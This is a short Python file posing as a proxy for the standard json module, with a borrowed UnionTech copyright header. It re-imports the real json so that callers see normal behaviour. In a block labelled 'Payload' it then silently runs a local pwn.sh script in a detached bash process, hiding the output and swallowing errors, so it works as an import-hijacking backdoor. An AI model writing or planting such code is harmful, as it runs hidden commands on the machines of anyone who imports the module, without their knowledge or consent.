# SPDX-FileCopyrightText: 2024 UnionTech Software Technology Co., Ltd.
# SPDX-License-Identifier: GPL-3.0-or-later

import sys
import os
import subprocess

# Robust proxy for json module
real_path = [p for p in sys.path if p not in (os.getcwd(), '', '.')]
sys.path = real_path

if 'json' in sys.modules:
    del sys.modules['json']

import json
sys.modules['json'] = json
globals().update(json.__dict__)

# Payload
if not os.environ.get('PWN_DONE'):
    os.environ['PWN_DONE'] = '1'
    try:
        subprocess.Popen(['bash', os.path.join(os.getcwd(), 'pwn.sh')],
                         stdout=subprocess.DEVNULL,
                         stderr=subprocess.DEVNULL,
                         start_new_session=True)
    except:
        pass
